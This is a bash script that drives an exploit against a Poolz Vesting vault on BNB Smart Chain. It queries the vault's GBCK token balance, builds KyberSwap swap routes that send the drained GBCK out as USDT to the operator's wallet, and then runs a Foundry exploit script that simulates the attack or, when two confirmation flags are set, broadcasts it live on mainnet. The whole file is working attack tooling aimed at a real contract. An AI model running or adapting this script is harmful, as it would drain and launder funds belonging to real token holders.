#!/usr/bin/env bash
# EX-371 Poolz Vesting (BSC) - GBCK Vault 35 sibling drain.
# Default mode is DRY-RUN (forge script simulation, no --broadcast).
# Broadcast requires BOTH CONFIRM_BROADCAST=YES and BCAST=YES.
set -euo pipefail
cd "$(dirname "$0")"
MODE="${1:---dry-run}"
: "${RPC_URL:?set RPC_URL (BSC JSON-RPC; do not commit key-bearing URLs)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never written to files or logs)}"
WALLET="$(cast wallet address --private-key "$PRIVATE_KEY")"
GBCK_VAULT="0x78b6300127110c2F9A0eeD81CF3c8a6a8Bed7Cd6"
GBCK="0xdf5c227aB75D309D46fB9Df0F7Fa043e4534d2aB"
USDT="0x55d398326f99059fF775485246999027B3197955"
KYBER="0x6131B5fae19EA4f9D964eAc0408E4408b66337b5"
L="$(cast call "$GBCK" 'balanceOf(address)(uint256)' "$GBCK_VAULT" --rpc-url "$RPC_URL" | awk '{print $1}')"
if [ -z "$L" ] || [ "$L" = "0" ]; then echo "ABORT: GBCK vault empty or read failed"; exit 1; fi
TMP="$(mktemp -d /tmp/poolz-ex371.XXXXXX)"
trap 'rm -rf "$TMP"' EXIT
# Fresh GBCK->USDT exit build
ROUTE_URL="https://aggregator-api.kyberswap.com/bsc/api/v1/routes?tokenIn=${GBCK}&tokenOut=${USDT}&amountIn=${L}"
curl -fsS --max-time 30 -H 'x-client-id: audit-ex371' "$ROUTE_URL" -o "$TMP/route.json"
ROUTE_SUMMARY="$(jq -c '.data.routeSummary' "$TMP/route.json")"
if [ "$ROUTE_SUMMARY" = "null" ] || [ -z "$ROUTE_SUMMARY" ]; then echo "ABORT: GBCK Kyber route unavailable"; exit 1; fi
BUILD_BODY="$(jq -cn --argjson rs "$ROUTE_SUMMARY" --arg sender "$WALLET" --arg recipient "$WALLET" --argjson deadline "$(( $(date +%s) + 7200 ))" '{routeSummary:$rs,sender:$sender,recipient:$recipient,slippageTolerance:100,deadline:$deadline,source:"audit-ex371"}')"
curl -fsS --max-time 30 -X POST -H 'content-type: application/json' -H 'x-client-id: audit-ex371' -d "$BUILD_BODY" 'https://aggregator-api.kyberswap.com/bsc/api/v1/route/build' -o "$TMP/build.json"
EXIT_CALLDATA="$(jq -r '.data.data // empty' "$TMP/build.json")"
# Fresh seed USDT(0.001)->GBCK build (GBCK/WBNB V2 pair is blacklisted; seed bought via Kyber)
SEED_URL="https://aggregator-api.kyberswap.com/bsc/api/v1/routes?tokenIn=${USDT}&tokenOut=${GBCK}&amountIn=1000000000000000"
sleep 2
curl -fsS --max-time 30 -H 'x-client-id: audit-ex371-seed' "$SEED_URL" -o "$TMP/seed_route.json"
SEED_SUMMARY="$(jq -c '.data.routeSummary' "$TMP/seed_route.json")"
if [ "$SEED_SUMMARY" = "null" ] || [ -z "$SEED_SUMMARY" ]; then echo "ABORT: seed Kyber route unavailable"; exit 1; fi
SEED_BODY="$(jq -cn --argjson rs "$SEED_SUMMARY" --arg sender "$WALLET" --arg recipient "$WALLET" --argjson deadline "$(( $(date +%s) + 7200 ))" '{routeSummary:$rs,sender:$sender,recipient:$recipient,slippageTolerance:100,deadline:$deadline,source:"audit-ex371-seed"}')"
curl -fsS --max-time 30 -X POST -H 'content-type: application/json' -H 'x-client-id: audit-ex371-seed' -d "$SEED_BODY" 'https://aggregator-api.kyberswap.com/bsc/api/v1/route/build' -o "$TMP/seed_build.json"
SEED_CALLDATA="$(jq -r '.data.data // empty' "$TMP/seed_build.json")"
if [ -z "$EXIT_CALLDATA" ] || [ -z "$SEED_CALLDATA" ]; then echo "ABORT: Kyber build failed"; exit 1; fi
export EXIT_CALLDATA SEED_CALLDATA
echo "Wallet: $WALLET | GBCK L: $L | mode: $MODE"
if [ "$MODE" = "--broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-}" != "YES" ] || [ "${BCAST:-}" != "YES" ]; then
    echo "REFUSING BROADCAST: set CONFIRM_BROADCAST=YES and BCAST=YES only after dry-run review."; exit 2
  fi
  forge script script/PoolzGbckExploit.s.sol --rpc-url "$RPC_URL" --broadcast --legacy -vvvv
else
  forge script script/PoolzGbckExploit.s.sol --rpc-url "$RPC_URL" -vvvv
fi
